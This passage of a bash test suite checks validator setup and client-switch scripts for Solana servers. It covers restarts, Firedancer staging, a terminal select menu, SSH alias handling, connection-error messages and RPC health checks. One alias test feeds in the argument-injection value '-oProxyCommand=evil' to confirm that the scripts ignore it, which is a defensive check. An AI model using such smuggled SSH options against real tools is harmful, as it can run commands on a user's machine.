  it "a new server is left stopped, and told to start through the service"
  sw_run fresh-n "inactive inactive not-found none" "BUILD|NONE|" "" --client-version v4.4.1-jito
  assert_contains "$out" "sudo systemctl start sol"
  assert_contains "$out" "only the service has the capabilities the validator needs"
  assert_not_contains "$(cat "$WORK/fresh-n.scripts")" "systemctl start sol"

  it "a new server that needs a reboot is told to reboot instead of start"
  sw_run fresh-rb "inactive inactive not-found none" "BUILD|NONE|" '*reboot-required*|yes' --client-version v4.4.1-jito
  assert_contains "$out" "sudo reboot"
  assert_not_contains "$out" "sudo systemctl start sol"
  assert_not_contains "$(cat "$WORK/fresh-rb.scripts")" "systemctl reboot"

  it "--start starts the service and waits for it to stay up"
  sw_run fresh-s "inactive inactive not-found none" "BUILD|NONE|" '*systemctl is-active sol*|active' --client-version v4.4.1-jito --start
  assert_contains "$(cat "$WORK/fresh-s.scripts")" "systemctl start sol"
  assert_not_contains "$(cat "$WORK/fresh-s.scripts")" "systemctl reboot"
  assert_contains "$out" "The validator is running"
  assert_contains "$out" "rc=0"

  it "--start fails the run when the service does not come up"
  sw_run fresh-sf "inactive inactive not-found none" "BUILD|NONE|" '*systemctl is-active sol*|failed' --client-version v4.4.1-jito --start
  assert_contains "$out" "sol.service is not running"
  assert_contains "$out" "rc=1"

  it "--start reboots a server that needs it, and the service comes up with it"
  sw_run fresh-sr "inactive inactive not-found none" "BUILD|NONE|" \
    '*reboot-required*|yes\n*boot_id*|@count\n*systemctl is-active sol*|active' --client-version v4.4.1-jito --start
  assert_contains "$(cat "$WORK/fresh-sr.scripts")" "nohup sh -c 'sleep 2; systemctl reboot'"
  assert_not_contains "$(cat "$WORK/fresh-sr.scripts")" "systemctl start sol"
  assert_contains "$out" "The server is back up"
  assert_contains "$out" "The validator is running"
  assert_contains "$out" "rc=0"

  it "--start does not touch a validator that is already running"
  sw_run j2a-s "active inactive not-found jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" "" --client agave --client-version v4.4.1 --start
  assert_contains "$out" "The validator that is running was not touched"
  assert_not_contains "$(cat "$WORK/j2a-s.scripts")" "systemctl start sol"
  assert_not_contains "$(cat "$WORK/j2a-s.scripts")" "systemctl reboot"

  it "--start is not written to the flags kept on the host"
  assert_not_contains "$(cat "$WORK/fresh-s.scripts")" "--start"

  # --- Jito -> Agave, no restart ---
  sw_run j2a "active inactive not-found jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" "" --client agave --client-version v4.4.1

  it "a live Jito host is recognised"
  assert_contains "$out" "This host runs Jito today"

  it "asking for Agave builds Agave beside the Jito build"
  assert_contains "$out" "not agave from $AGAVE_REPO"
  assert_contains "$(cat "$WORK/j2a.scripts")" "CLIENT_REPO=$AGAVE_REPO"

  it "the new validator.sh has no Jito flags"
  assert_not_contains "$(sw_vsh j2a)" "--block-engine-url"
  assert_contains "$(sw_vsh j2a)" "--vote-account $PK"

  it "the running validator is left alone without --restart"
  assert_contains "$out" "The validator that is running was not touched"
  assert_not_contains "$(cat "$WORK/j2a.ssh")" " exit "

  it "the restart command is given, through the binary that is running"
  assert_contains "$out" "$EXE --ledger /home/sol/ledger exit --min-idle-time 20 --max-delinquent-stake 5"

  it "the run succeeds"
  assert_contains "$out" "rc=0"

  # --- Jito -> Agave with --restart ---
  sw_run j2a-r "active inactive not-found jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" \
    '*--version*|agave-validator 4.4.1\n*systemctl is-active sol*|active\n*readlink /proc*|/home/sol/new/agave-validator' \
    --client agave --client-version v4.4.1 --restart --min-idle-time 30

  it "--restart waits for a restart window before anything stops"
  assert_contains "$(cat "$WORK/j2a-r.ssh")" "$EXE --ledger /home/sol/ledger wait-for-restart-window --min-idle-time 30 --max-delinquent-stake 5"

  it "--restart exits through the binary that is running"
  assert_contains "$(cat "$WORK/j2a-r.ssh")" "$EXE --ledger /home/sol/ledger exit --min-idle-time 30 --max-delinquent-stake 5"

  it "the window comes before the exit, and both after validator.sh is written"
  order="$(grep -n -e 'validator.sh.arise-tmp' -e 'wait-for-restart-window' -e ' exit --min-idle-time' "$WORK/j2a-r.ssh" | sed -e 's/^[0-9]*://' -e 's/.*validator\.sh.*/vsh/' -e 's/.*wait-for.*/window/' -e 's/.* exit .*/exit/' | tr '\n' ' ')"
  assert_eq "$order" "vsh window exit "

  it "--restart tells perch, wherever it is installed, between the window and the exit"
  assert_contains "$(cat "$WORK/j2a-r.scripts")" "runuser -u sol -- /home/sol/perch/maint restart 1h"
  assert_contains "$(cat "$WORK/j2a-r.scripts")" "perch --config /etc/perch/config.toml maint restart 1h"

  it "--restart reports the validator back up"
  assert_contains "$out" "sol.service is active again, now running: /home/sol/new/agave-validator"
  assert_contains "$out" "rc=0"

  it "--restart is called off when the new binary does not run"
  sw_run j2a-bad "active inactive not-found jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" '*--version*|@fail' \
    --client agave --client-version v4.4.1 --restart
  assert_contains "$out" "not restarting"
  assert_not_contains "$(cat "$WORK/j2a-bad.ssh")" " exit "
  assert_contains "$out" "rc=1"

  it "--restart is called off when no restart window is found"
  sw_run j2a-nowin "active inactive not-found jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" \
    '*wait-for-restart-window*|@fail\n*--version*|agave-validator 4.4.1' --client agave --client-version v4.4.1 --restart
  assert_contains "$out" "No restart window was found"
  assert_not_contains "$(cat "$WORK/j2a-nowin.ssh")" " exit "

  # --- same client ---
  it "the same client and version is not rebuilt"
  sw_run same "active inactive not-found jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" "" --client-version v4.4.1-jito
  assert_contains "$out" "already installed — skipping build"
  assert_not_contains "$(cat "$WORK/same.scripts")" "cargo-install-all.sh"

  it "a new version of the same client is built"
  sw_run up "active inactive not-found jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" "" --client-version v4.4.2-jito
  assert_contains "$out" "Installed build is v4.4.1-jito; building v4.4.2-jito"
  assert_contains "$(cat "$WORK/up.scripts")" "CLIENT_VERSION=v4.4.2-jito"

  it "a build from an older version of this script counts as Jito"
  sw_run legacy "active inactive not-found jito $EXE" "BUILD|LEGACY|" "" --client agave --client-version v4.4.1
  assert_contains "$(cat "$WORK/legacy.scripts")" "CLIENT_REPO=$AGAVE_REPO"

  # --- leaving Hexis ---
  # A --hexis host has only the prebuilt Solana CLI in active_release
  sw_run unhexis "active inactive not-found hexis /home/sol/hexis/releases/v5/agave-validator" "BUILD|NONE|" "" --client-version v4.4.1-jito

  it "leaving Hexis builds the plain client: the prebuilt CLI is not taken for it"
  assert_contains "$(cat "$WORK/unhexis.scripts")" "cargo-install-all.sh"

  it "leaving Hexis drops the arb flags from validator.sh"
  assert_not_contains "$(sw_vsh unhexis)" "--arb-config"
  assert_contains "$(sw_vsh unhexis)" "--block-engine-url"

  it "leaving Hexis closes the Control port"
  assert_contains "$(cat "$WORK/unhexis.scripts")" 'ufw delete allow from "$HEXIS_CONTROL_ALLOW"'

  it "the Control port is not touched on a host that never ran Hexis"
  assert_not_contains "$(cat "$WORK/j2a.scripts")" 'ufw delete allow from "$HEXIS_CONTROL_ALLOW"'

  # --- a host that runs Firedancer ---
  sw_run fd2j "inactive active enabled jito" "BUILD|NONE|" "" --client-version v4.4.1-jito

  it "a Firedancer host is recognised"
  assert_contains "$out" "This host runs Firedancer today"

  it "the Agave-family client is installed beside Firedancer"
  assert_contains "$(cat "$WORK/fd2j.scripts")" "cargo-install-all.sh"
  assert_contains "$out" "jito is installed beside Firedancer"

  it "sol.service is not enabled next to a Firedancer that holds the identity"
  assert_contains "$(cat "$WORK/fd2j.scripts")" "HOLD_SOL=true"

  it "the switch itself is reawaken.sh rollback"
  assert_contains "$out" "Switch to it with:"
  assert_contains "$out" "  ./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key"
  assert_not_contains "$out" "reawaken.sh rollback --host"
  assert_contains "$out" "rc=0"

  it "Firedancer staged but not enabled does not hold sol.service back"
  sw_run fdstaged "active inactive disabled jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" "" --client-version v4.4.1-jito
  assert_contains "$(cat "$WORK/fdstaged.scripts")" "HOLD_SOL=false"

  # --restart there hands over to reawaken.sh, which reads the host itself and
  # asks before it stops anything. No answer is given here, so it stops at the question.
  fd_host "$WORK/fd-live-sw.facts" 'agave_active=inactive\nagave_enabled=disabled\nfd_active=active\nfd_enabled=enabled\nfd_unit=yes\nfd_release=v1.0.0\nfd_version=1.0.0\nfd_config=yes\nfd_signer=yes' "${KV}${JITO}"
  sw_run fd2j-r "inactive active enabled jito" "BUILD|NONE|" "$(sed 's/\\/\\\\/g' "$WORK/fd-live-sw.facts")" --client-version v4.4.1-jito --restart

  it "--restart on a Firedancer host hands over to reawaken.sh rollback"
  assert_contains "$out" "--restart: going on to the switch"
  assert_contains "$out" "This stops Firedancer on sol@1.2.3.4"

  it "and nothing is stopped without the operator's yes"
  assert_contains "$out" "Nothing changed"
  assert_not_contains "$(cat "$WORK/fd2j-r.scripts")" "systemctl stop firedancer"

  # --- a live host asked to become Firedancer ---
  # reawaken.sh stage runs for real here too, against a host whose validator.sh
  # is the Jito one. The binary handed over is a fake, so stage stops at its check.
  fd_host "$WORK/jito-live-sw.facts" '' "${KV}${JITO}"
  sw_run a2fd "active inactive not-found jito $EXE" "BUILD|v4.4.1-jito|$JITO_REPO" "$(sed 's/\\/\\\\/g' "$WORK/jito-live-sw.facts")" \
    --client firedancer --fd-binary "$WORK/binary" --concorde-tables "$ROOT/test/fixtures/concorde-tables.toml"

  it "validator.sh of the running validator is not rewritten on the way to Firedancer"
  assert_contains "$out" "validator.sh left as it is"
  assert_not_contains "$(cat "$WORK/a2fd.ssh")" "validator.sh.arise-tmp"

  it "nor is its unit, and it stays enabled until the cutover"
  assert_contains "$(cat "$WORK/a2fd.scripts")" "KEEP_RUNNING_SETUP=true"
  assert_contains "$out" "Staging Firedancer (this starts nothing)"

  it "reawaken.sh stages from the Jito validator.sh that was left in place"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Jito -> Firedancer with the Concorde)"
  assert_contains "$out" "Block Engine:   https://ny.mainnet.block-engine.jito.wtf"

  it "a Firedancer binary that does not run stops the staging, and arise.sh says how to resume"
  assert_contains "$out" "The uploaded binary does not run on this host — nothing has been changed"
  assert_contains "$out" "Staging Firedancer did not finish"
  assert_contains "$out" "rc=1"

  it "--concorde-tables is refused without the firedancer client"
  assert_contains "$(arise "${sw_base[@]}" --dry-run --concorde-tables "$ROOT/test/fixtures/concorde-tables.toml")" "only go with --client firedancer"

  # --- flags ---
  it "--min-idle-time must be a number"
  assert_contains "$(arise "${sw_base[@]}" --dry-run --min-idle-time soon)" "--min-idle-time must be a number of minutes"

  it "--max-delinquent-stake must be a number"
  assert_contains "$(arise "${sw_base[@]}" --dry-run --max-delinquent-stake lots)" "--max-delinquent-stake must be a percentage"

  it "a dry run says what --restart would do"
  assert_contains "$(arise "${sw_base[@]}" --dry-run --restart)" "[DRY RUN] --restart: if a validator is running, would wait for a restart window"
fi

if should_run "select"; then
group "the select list"
  # A list drawn at a terminal cannot be driven through a pipe, so these run on
  # a pseudo-terminal with the keys typed at it (test/pty-run.py).
  cat > "$WORK/sel.sh" <<'SEL'
source "$1/lib/hexis.sh"
ui_select "Pick one" "alpha  first" "beta   second" "gamma  third"
echo "CHOICE=$UI_CHOICE"
SEL
  sel() { python3 "$ROOT/test/pty-run.py" "$1" bash "$WORK/sel.sh" "$ROOT" | tr -d '\r' | grep -a -o 'CHOICE=-\{0,1\}[0-9]*'; }

  it "Enter takes the line the list starts on"
  assert_eq "$(sel '\r')" "CHOICE=0"
  it "down moves to the next line"
  assert_eq "$(sel '\e[B\r')" "CHOICE=1"
  it "up from the first line goes round to the last"
  assert_eq "$(sel '\e[A\r')" "CHOICE=2"
  it "down from the last line goes round to the first"
  assert_eq "$(sel '\e[B\e[B\e[B\r')" "CHOICE=0"
  it "j and k move as the arrows do"
  assert_eq "$(sel 'jjk\r')" "CHOICE=1"
  it "a digit jumps to that line"
  assert_eq "$(sel '3\r')" "CHOICE=2"
  it "a digit past the end is ignored"
  assert_eq "$(sel '9\r')" "CHOICE=0"
  it "q leaves without choosing"
  assert_eq "$(sel 'q')" "CHOICE=-1"
  it "Esc leaves without choosing"
  assert_eq "$(sel '\e')" "CHOICE=-1"
  it "moving and then leaving still chooses nothing"
  assert_eq "$(sel '\e[Bq')" "CHOICE=-1"
  it "the cursor is put back when the list is done"
  assert_contains "$(python3 "$ROOT/test/pty-run.py" '\r' bash "$WORK/sel.sh" "$ROOT")" $'\033[?25h'

  # system.sh at a terminal, with the scripts behind the goals stood in for
  sk="$WORK/select-checkout"; mkdir -p "$sk"
  cp "$ROOT/system.sh" "$sk/"; cp -R "$ROOT/lib" "$sk/"
  for s in reawaken.sh ascend.sh; do
    printf '#!/usr/bin/env bash\necho "FAKE %s $*"\nexit 0\n' "$s" > "$sk/$s"; chmod +x "$sk/$s"
  done
  printf '%s\n' '*echo ok*|ok' '*system-facts*|agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.1.0+concorde.1\nfd_config=yes\nfd_arb=yes' \
    '*cat /home/sol/validator.sh*|#!/bin/bash\nexec agave-validator \\\\\\\\\n    --identity /home/sol/identity.json \\\\\\\\\n    --block-engine-url https://ny.mainnet.block-engine.jito.wtf \\\\\\\\\n    --expected-genesis-hash 5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d \\\\\\\\\n    --ledger /mnt/ledger' > "$WORK/select-host.responses"
  ssys() { ( cd "$sk" && STUB_RELEASES='v26.2.0+concorde.1|firedancer-linux-amd64' STUB_RESPONSES="$WORK/select-host.responses" \
             python3 "$ROOT/test/pty-run.py" "$1" ./system.sh --host 1.2.3.4 --ssh-key "$WORK/key" ) | tr -d '\r'; }

  out="$(ssys '\r')"
  it "at a terminal system.sh offers the moves as a list, not a number to type"
  assert_contains "$out" "up/down to move, Enter to choose, q to leave"
  assert_not_contains "$out" "Choice [q]:"
  it "Enter on the first line runs that move"
  assert_contains "$out" "FAKE reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-tag v26.2.0+concorde.1"
  : > "$sk/fd"
  out="$(ssys '\e[B\rfd\r')"
  it "the second is the move to vanilla Firedancer, which asks for the binary you built"
  assert_contains "$out" "Path to the vanilla Firedancer binary you built"
  it "and hands it on with the move"
  assert_contains "$out" "FAKE reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary fd"
  out="$(ssys '\e[B\r\r')"
  it "Enter at that question leaves the host as it is"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "FAKE"
  it "the third goes back to the client behind Firedancer, under that client's name"
  assert_contains "$(ssys '\e[B\e[B\r')" "FAKE reawaken.sh rollback --host 1.2.3.4"
  out="$(ssys '\e[B\e[B\e[B\ra.test:18200,b.test:18200\r')"
  it "the fourth is the move to FireYuca, which asks for the builders the Yuca team gave"
  assert_contains "$out" "Builders, primary first, as host:port[,host:port]"
  it "and hands them on with the move"
  assert_contains "$out" "FAKE reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --yuca --yuca-builders a.test:18200,b.test:18200"
  out="$(ssys '\e[B\e[B\e[B\rhttp://a.test\r\r')"
  it "builders that are not host:port are asked for again, and Enter then leaves the host as it is"
  assert_contains "$out" "each as host:port, with no http:// in front"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "FAKE"
  out="$(ssys '\e[B\e[B\e[B\e[B\rfd\r')"
  it "the fifth is the move to FireBAM, which asks for the binary you built from Jito's source"
  assert_contains "$out" "Path to the FireBAM binary you built"
  assert_contains "$out" "FAKE reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --bam --fd-binary fd"
  out="$(ssys '\e[B\e[B\e[B\e[B\e[B\r')"
  it "the last line leaves the host as it is"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "FAKE"
  out="$(ssys 'q')"
  it "q leaves the host as it is"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "FAKE"
fi

if should_run "alias"; then
group "SSH config aliases and why a connection failed"
  # shellcheck source=../lib/hexis.sh
  source "${ROOT}/lib/hexis.sh"
  # shellcheck source=../lib/remote.sh
  source "${ROOT}/lib/remote.sh"

  mkdir -p "$WORK/home/.ssh"
  cp "$WORK/key" "$WORK/home/.ssh/alias_key"
  {
    echo "chimp_main|5.6.7.8|~/.ssh/alias_key|22|"
    echo "nokey|5.6.7.9||22|"
    echo "jumped|5.6.7.10|$WORK/key|22|bastion"
    echo "oddport|5.6.7.11|$WORK/key|2222|"
    echo "missingkey|5.6.7.12|~/.ssh/not-there|22|"
  } > "$WORK/sshconfig"
  al() { ( export HOME="$WORK/home" STUB_SSH_CONFIG="$WORK/sshconfig"; SSH_HOST="$1"; SSH_KEY="${2-}"
           resolve_host_alias >/dev/null; echo "$SSH_HOST|$SSH_KEY|$HOST_ALIAS|$KEY_FROM_CONFIG" ); }

  it "an alias becomes its address, with the key its config names"
  assert_eq "$(al chimp_main)" "5.6.7.8|$WORK/home/.ssh/alias_key|chimp_main|true"
  it "a key given on the command line wins over the config's"
  assert_eq "$(al chimp_main /my/key)" "5.6.7.8|/my/key|chimp_main|false"
  it "an alias with no key of its own leaves the key to be asked for"
  assert_eq "$(al nokey)" "5.6.7.9||nokey|false"
  it "a key the config names but that does not exist is not used"
  assert_eq "$(al missingkey)" "5.6.7.12||missingkey|false"
  it "an alias with a proxy is connected to through the alias, so ssh keeps the proxy"
  assert_eq "$(al jumped)" "jumped|$WORK/key|jumped|true"
  it "and so is one with its own port"
  assert_eq "$(al oddport)" "oddport|$WORK/key|oddport|true"
  it "an IP address is left alone"
  assert_eq "$(al 1.2.3.4 /k)" "1.2.3.4|/k||false"
  it "a name the config does not know is left alone"
  assert_eq "$(al validator.example.com /k)" "validator.example.com|/k||false"
  it "something that is not a name is never looked up"
  assert_eq "$(al '-oProxyCommand=evil' /k)" "-oProxyCommand=evil|/k||false"
  it "a user@ in front of an alias is dropped before it is looked up"
  assert_eq "$(al sol@chimp_main)" "5.6.7.8|$WORK/home/.ssh/alias_key|chimp_main|true"

  al_host() {
    printf '%s\n' '*echo ok*|ok' '*system-facts*|agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no' \
      '*cat /home/sol/validator.sh*|#!/bin/bash\nexec agave-validator \\\\\\\\\n    --identity /home/sol/identity.json \\\\\\\\\n    --block-engine-url https://ny.mainnet.block-engine.jito.wtf \\\\\\\\\n    --expected-genesis-hash 5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d \\\\\\\\\n    --ledger /mnt/ledger'
  }
  al_host > "$WORK/alias-host.responses"
  export STUB_RELEASES='v26.2.0+concorde.1|firedancer-linux-amd64\nv5.0.0+concorde.1|agave-validator-linux-amd64,checksums.txt'
  out=$(HOME="$WORK/home" STUB_SSH_CONFIG="$WORK/sshconfig" STUB_RESPONSES="$WORK/alias-host.responses" \
        STUB_LOG="$WORK/alias.log" system --host chimp_main)
  it "system.sh takes the address and key from the alias, with no --ssh-key"
  assert_contains "$out" "Host:            sol@5.6.7.8"
  it "it connects to the address with the config's key"
  assert_contains "$(cat "$WORK/alias.log")" "-i $WORK/home/.ssh/alias_key sol@5.6.7.8"
  it "each move is offered as this script with the goal, by alias"
  assert_contains "$out" "./system.sh firedancer --host chimp_main"
  it "and carries no key path"
  assert_not_contains "$(grep -F 'system.sh firedancer' <<<"$out")" "--ssh-key"
  it "the command that goal hands over to uses the alias too"
  assert_contains "$(HOME="$WORK/home" STUB_SSH_CONFIG="$WORK/sshconfig" STUB_RESPONSES="$WORK/alias-host.responses" \
    system firedancer --host chimp_main --print)" "Would run: ./reawaken.sh stage --host chimp_main --fd-tag"

  out=$(HOME="$WORK/home" STUB_SSH_CONFIG="$WORK/sshconfig" STUB_RESPONSES="$WORK/alias-host.responses" \
        system --host chimp_main --ssh-key "$WORK/key")
  it "a key given beside the alias is carried in the printed commands"
  assert_contains "$out" "--host chimp_main --ssh-key $WORK/key"

  out=$(HOME="$WORK/home" STUB_SSH_CONFIG="$WORK/sshconfig" system --host nokey)
  it "an alias with no key says how to give one"
  assert_contains "$out" "--ssh-key is required (or --host <an alias in your SSH config that has an IdentityFile>)"

  for script in ascend reawaken; do
    mode=upgrade; extra=(--hexis-binary "$WORK/binary")
    if [[ "$script" == reawaken ]]; then mode=status; extra=(); fi
    it "$script.sh takes an alias too"
    out=$( (cd "$ROOT" && HOME="$WORK/home" STUB_SSH_CONFIG="$WORK/sshconfig" STUB_EXIT=1 \
      ./"$script".sh "$mode" --host chimp_main ${extra[@]+"${extra[@]}"}) 2>&1 )
    assert_contains "$out" "Host: sol@5.6.7.8"
  done
  it "arise.sh takes an alias too"
  out=$(HOME="$WORK/home" STUB_SSH_CONFIG="$WORK/sshconfig" arise --host chimp_main --identity "$WORK/id.json" \
    --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network testnet --client-version v4.4.1-jito --dry-run)
  assert_contains "$out" "sol@5.6.7.8"
  it "arise.sh does not record how the host was reached"
  assert_not_contains "$(sed -n '/\.arise-flags (mode 600)/,/^$/p' <<<"$out")" "chimp_main"

  # Why a connection failed
  SSH_KEY="$WORK/key"
  ex() { ssh_explain_failure "$1" "sol@1.2.3.4"; }
  it "a timeout is told apart"
  assert_contains "$(ex 'ssh: connect to host 1.2.3.4 port 22: Operation timed out')" "no answer from 1.2.3.4 within 10 seconds"
  it "Linux's wording of a timeout is the same case"
  assert_contains "$(ex 'ssh: connect to host 1.2.3.4 port 22: Connection timed out')" "no answer from 1.2.3.4"
  it "a refused connection is told apart"
  assert_contains "$(ex 'ssh: connect to host 1.2.3.4 port 22: Connection refused')" "nothing accepts SSH on port 22"
  it "a refused key names the user and what to check"
  assert_contains "$(ex 'sol@1.2.3.4: Permission denied (publickey).')" "refused this key for 'sol': that user does not exist there, or the key is not in its authorized_keys"
  it "a key with no passphrase is not blamed on the agent"
  assert_not_contains "$(ex 'sol@1.2.3.4: Permission denied (publickey).')" "passphrase"
  ssh-keygen -q -t ed25519 -N 'a passphrase' -f "$WORK/lockedkey" <<<y >/dev/null 2>&1
  it "a key with a passphrase that no agent holds is pointed out"
  assert_contains "$(SSH_KEY="$WORK/lockedkey" SSH_AUTH_SOCK="$WORK/no-agent" ex 'sol@1.2.3.4: Permission denied (publickey).')" \
    "has a passphrase and is not loaded in your ssh-agent"
  it "a changed host key says not to connect unless the server was reinstalled"
  out=$(ex '@@@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @@@
Host key verification failed.')
  assert_contains "$out" "ssh-keygen -R 1.2.3.4"
  assert_contains "$out" "do not connect"
  it "a name that does not resolve is told apart"
  assert_contains "$(ex 'ssh: Could not resolve hostname nope: nodename nor servname provided')" "does not resolve"
  it "a connection closed before login suggests a ban"
  assert_contains "$(ex 'kex_exchange_identification: Connection closed by remote host')" "fail2ban may have banned this address"
  it "an error it does not know is quoted, without control characters"
  assert_eq "$(ex "$(printf 'first line\nsomething \033[31mnew\033[0m happened')")" "ssh said: something [31mnew[0m happened"
  it "no error text at all is said plainly"
  assert_eq "$(ex '')" "ssh gave no reason"

  out=$(STUB_SSH_FAIL='ssh: connect to host 1.2.3.4 port 22: Connection refused' system --host 1.2.3.4 --ssh-key "$WORK/key")
  it "system.sh says why a host cannot be reached"
  assert_contains "$out" "Why: 1.2.3.4 answers, but nothing accepts SSH on port 22"
  it "and still says how a new server is set up"
  assert_contains "$out" "./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key -- \\"

  for script in ascend reawaken; do
    mode=upgrade; extra=(--hexis-binary "$WORK/binary")
    if [[ "$script" == reawaken ]]; then mode=status; extra=(); fi
    it "$script.sh says why a host cannot be reached"
    out=$( (cd "$ROOT" && STUB_SSH_FAIL='sol@1.2.3.4: Permission denied (publickey).' \
      ./"$script".sh "$mode" --host 1.2.3.4 --ssh-key "$WORK/key" ${extra[@]+"${extra[@]}"}) 2>&1 )
    assert_contains "$out" "Why: 1.2.3.4 refused this key for 'sol'"
  done

  it "arise.sh says why the admin login failed"
  out=$(STUB_SSH_FAIL='ssh: connect to host 1.2.3.4 port 22: Operation timed out' arise --host 1.2.3.4 --ssh-key "$WORK/key" \
    --identity "$WORK/id.json" --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network testnet --client-version v4.4.1-jito)
  assert_contains "$out" "Why: no answer from 1.2.3.4 within 10 seconds"
  it "arise.sh says why the --root-user login failed"
  out=$(STUB_SSH_FAIL='root@1.2.3.4: Permission denied (publickey).' arise --host 1.2.3.4 --ssh-key "$WORK/key" --root-user root \
    --identity "$WORK/id.json" --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network testnet --client-version v4.4.1-jito)
  assert_contains "$out" "Why: 1.2.3.4 refused this key for 'root'"
fi

if should_run "health"; then
group "validator health in system.sh"
  # shellcheck source=../lib/hexis.sh
  source "${ROOT}/lib/hexis.sh"
  # shellcheck source=../lib/firedancer.sh
  source "${ROOT}/lib/firedancer.sh"

  # Run the generated host lines here. curl is a stub that answers each RPC
  # method with the file of that name, and nothing when there is none.
  hc="$(mktemp -d)"; mkdir "$hc/bin" "$hc/rpc"
  cat > "$hc/bin/curl" <<'STUB'
#!/usr/bin/env bash
while [[ $# -gt 0 ]]; do [[ "$1" == "-d" ]] && body="$2"; shift; done
method=$(sed -n 's/.*"method":"\([A-Za-z]*\)".*/\1/p' <<<"$body")
printf '%s\n' "$body" >> "$HC_RPC/requests"
[[ -f "$HC_RPC/$method" ]] && cat "$HC_RPC/$method"
exit 0
STUB
  chmod +x "$hc/bin/curl"
  HC_ID="DenT1ty111111111111111111111111111111111111"
  HC_VOTE="7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2"
  hc_run() { ( export HC_RPC="$hc/rpc"; PATH="$hc/bin:$PATH"; eval "$(host_health_cmd 8899 "${1-$HC_ID}" "${2-$HC_VOTE}")" ) 2>&1; }
  hc_set() { printf '%s\n' "$2" > "$hc/rpc/$1"; }
  hc_healthy() {
    rm -f "$hc/rpc/"*
    hc_set getHealth '{"jsonrpc":"2.0","result":"ok","id":1}'
    hc_set getEpochInfo '{"jsonrpc":"2.0","result":{"absoluteSlot":300001000,"epoch":700,"slotIndex":1000,"slotsInEpoch":432000},"id":1}'
    hc_set getLeaderSchedule "{\"jsonrpc\":\"2.0\",\"result\":{\"$HC_ID\":[100,101,102,103,2500,2501,2502,2503]},\"id\":1}"
    hc_set getVoteAccounts "{\"jsonrpc\":\"2.0\",\"result\":{\"current\":[{\"votePubkey\":\"$HC_VOTE\",\"nodePubkey\":\"$HC_ID\",\"activatedStake\":123456789000000,\"lastVote\":300000998}],\"delinquent\":[]},\"id\":1}"
  }

  hc_healthy
  out=$(hc_run)
  it "a healthy node is caught up"
  assert_contains "$out" "behind=0"
  it "the next leader slot is counted from where the epoch is now"
  assert_contains "$out" "leader_in=1500"
  it "leader slots already past are not counted as left"
  assert_eq "$(grep -E '^leader_(total|left)=' <<<"$out" | paste -sd' ' -)" "leader_total=8 leader_left=4"
  it "the vote account is voting, with its lag and stake"
  assert_eq "$(grep -E '^(vote|vote_lag|stake_sol|vote_here)=' <<<"$out" | paste -sd' ' -)" "vote=current vote_lag=2 stake_sol=123456 vote_here=yes"
  it "the epoch and how far through it is are given"
  assert_eq "$(grep -E '^epoch' <<<"$out" | paste -sd' ' -)" "epoch=700 epoch_pct=0"
  it "the leader schedule is asked for this identity only"
  assert_contains "$(cat "$hc/rpc/requests")" "\"method\":\"getLeaderSchedule\",\"params\":[null,{\"identity\":\"$HC_ID\"}]"
  it "and the vote accounts for this vote account only"
  assert_contains "$(cat "$hc/rpc/requests")" "\"votePubkey\":\"$HC_VOTE\""

  hc_set getHealth '{"jsonrpc":"2.0","error":{"code":-32005,"message":"Node is behind by 42 slots","data":{"numSlotsBehind":42}},"id":1}'
  it "a node that is behind says by how many slots"
  assert_contains "$(hc_run)" "behind=42"

  hc_set getHealth '{"jsonrpc":"2.0","error":{"code":-32005,"message":"Node is unhealthy","data":{}},"id":1}'
  it "a node that is unhealthy without a number says so"
  assert_contains "$(hc_run)" "behind=unknown"

  hc_healthy
  hc_set getVoteAccounts "{\"jsonrpc\":\"2.0\",\"result\":{\"current\":[],\"delinquent\":[{\"votePubkey\":\"$HC_VOTE\",\"nodePubkey\":\"0therNode1111111111111111111111111111111111\",\"activatedStake\":5000000000,\"lastVote\":299990000}]},\"id\":1}"
  out=$(hc_run)
  it "a delinquent vote account is reported as that"
  assert_contains "$out" "vote=delinquent"
  it "a vote account that votes through another identity is told apart"
  assert_contains "$out" "vote_here=no"

  hc_set getVoteAccounts '{"jsonrpc":"2.0","result":{"current":[],"delinquent":[]},"id":1}'
  it "a vote account the node does not know is absent"
  assert_contains "$(hc_run)" "vote=absent"

  hc_set getLeaderSchedule '{"jsonrpc":"2.0","result":{},"id":1}'
  out=$(hc_run)
  it "an identity with no leader slots has none"
  assert_contains "$out" "leader_total=0"
  it "and no next one"
  assert_not_contains "$out" "leader_in="

  hc_healthy
  out=$(hc_run "" "")
  it "with no identity or vote account, sync is still read"
  assert_contains "$out" "behind=0"
  it "and nothing is said about leader slots or votes"
  assert_not_contains "$out" "leader_total"
  assert_not_contains "$out" "vote="

  rm -f "$hc/rpc/"*
  it "an RPC that does not answer is down, and nothing else is said"
  assert_eq "$(hc_run)" "rpc=down"

  hc_set getHealth '<html>502 Bad Gateway</html>'
  it "an answer that is not JSON counts as down"
  assert_eq "$(hc_run)" "rpc=down"

